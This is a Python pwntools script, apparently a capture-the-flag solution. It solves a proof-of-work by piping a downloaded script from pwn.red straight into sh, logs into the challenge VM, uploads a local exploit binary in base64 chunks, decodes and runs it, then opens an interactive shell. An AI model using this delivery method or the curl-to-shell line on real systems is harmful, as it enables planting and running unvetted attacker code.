#!/usr/bin/env python3
from pwn import *
import base64
import time
import subprocess
import re

HOST = "34.26.243.6"
PORT = 5000

def solve_pow(challenge):
    match = re.search(r'curl -sSfL https://pwn.red/pow \| sh -s (.+)', challenge)
    if not match:
        return None
    pow_args = match.group(1)
    print(f"[*] Solving PoW...")
    result = subprocess.run(
        f"curl -sSfL https://pwn.red/pow | sh -s {pow_args}",
        shell=True, capture_output=True, timeout=120
    )
    return result.stdout.decode().strip()

def main():
    with open("solve_tiny", "rb") as f:
        data = f.read()
    b64 = base64.b64encode(data).decode()
    print(f"[*] Binary: {len(data)} bytes, b64: {len(b64)}")

    io = remote(HOST, PORT)
    data_recv = io.recvuntil(b"solution:", timeout=60).decode()
    sol = solve_pow(data_recv)
    if not sol:
        print("[-] PoW fail")
        return

    io.sendline(sol.encode())
    print("[*] Waiting boot...")
    io.recvuntil(b"buildroot login:", timeout=120)

    io.sendline(b"ctf")
    time.sleep(2)
    try: io.recv(timeout=1)
    except: pass

    # Use echo -n with append, suppress output
    print("[*] Uploading via echo...")
    io.sendline(b"exec 2>/dev/null")  # Suppress stderr
    time.sleep(0.1)
    io.sendline(b"rm -f /tmp/e.b64")
    time.sleep(0.1)

    chunk_size = 500
    chunks = [b64[i:i+chunk_size] for i in range(0, len(b64), chunk_size)]
    
    for i, chunk in enumerate(chunks):
        # Use stty to reduce echo and speed things up
        cmd = f"echo -n '{chunk}'>>/tmp/e.b64"
        io.sendline(cmd.encode())
        time.sleep(0.05)  # Reduced sleep
        if i % 200 == 0:
            print(f"[*] {i}/{len(chunks)} ({i*100//len(chunks)}%)")
            # Drain any output periodically
            try: io.recv(timeout=0.1)
            except: pass

    time.sleep(2)
    print("[*] Verifying upload...")
    io.sendline(b"wc -c /tmp/e.b64")
    time.sleep(0.5)
    
    print("[*] Decoding...")
    io.sendline(b"base64 -d /tmp/e.b64 > /tmp/e && chmod +x /tmp/e")
    time.sleep(1)
    io.sendline(b"ls -la /tmp/e && file /tmp/e")
    time.sleep(1)
    
    try:
        out = io.recv(timeout=2)
        print(out.decode(errors='ignore')[-800:])
    except: pass

    print("[*] Running exploit...")
    io.sendline(b"/tmp/e")
    io.interactive()

if __name__ == "__main__":
    main()
